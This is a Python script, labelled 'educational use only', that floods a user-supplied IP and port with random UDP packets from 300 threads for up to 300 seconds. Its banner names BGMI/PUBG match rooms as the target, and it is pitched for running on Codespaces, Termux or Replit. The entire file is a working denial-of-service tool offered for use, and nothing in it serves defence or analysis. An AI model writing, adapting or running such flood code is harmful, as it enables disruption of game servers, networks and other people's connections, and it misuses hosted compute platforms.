# BGMI / PUBG Match Room Flood Script (Educational Use Only
# Works in GitHub Codespaces, Termux, Replit, etc.
# Author: Community 2025

import socket
import random
import threading
import time
import sys

def print_banner():
    print("""
    ╔══════════════════════════════════════════╗
    ║      BGMI Match Room Flood Tool v1.0     ║
    ║        Educational Purpose Only          ║
    ╚══════════════════════════════════════════╝
    """)

def udp_flood(target_ip, target_port, duration):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    bytes_to_send = random._urandom(1024)  # 1KB random payload
    timeout = time.time() + duration
    sent = 0

    print(f"[+] Attack started on {target_ip}:{target_port} for {duration} seconds")
    
    while True:
        try:
            if time.time() > timeout:
                break
            sock.sendto(bytes_to_send, (target_ip, target_port))
            sent += 1
            if sent % 1000 == 0:
                print(f"[+] {sent} packets sent...")
        except:
            pass
    
    print(f"[+] Attack finished. Total packets sent: {sent}")

# ———————— Main ————————
print_banner()

try:
    ip   = input("Enter Target IP   : ")
    port = int(input("Enter Target Port : "))
    duration = int(input("Enter Time (seconds) : "))
except:
    print("[-] Invalid input!")
    sys.exit()

if duration > 300:
    print("[-] Max 300 seconds allowed for safety.")
    duration = 300

# Start 300 threads (good balance for Codespaces/Termux)
threads = []
for i in range(300):
    t = threading.Thread(target=udp_flood, args=(ip, port, duration))
    t.start()
    threads.append(t)

# Wait for all threads to finish
for t in threads:
    t.join()

print("\n[+] All done. Stay safe!")